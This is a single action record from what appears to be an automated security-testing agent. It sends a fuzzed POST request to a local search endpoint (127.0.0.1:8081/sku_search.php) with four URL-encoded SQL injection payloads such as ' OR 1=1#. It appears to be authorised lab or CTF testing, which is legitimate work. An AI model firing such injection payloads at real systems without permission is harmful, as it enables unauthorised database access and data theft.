# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"packet":"POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nsearch={{params(p)}}","variables":{"p":["testitem%27%20OR%20%271%27%3D%271","testitem%27%23","testitem%27%20OR%201%3D1%23","%27%20OR%201%3D1%23"]}},"identifier":"search_sqli_variants"}
```

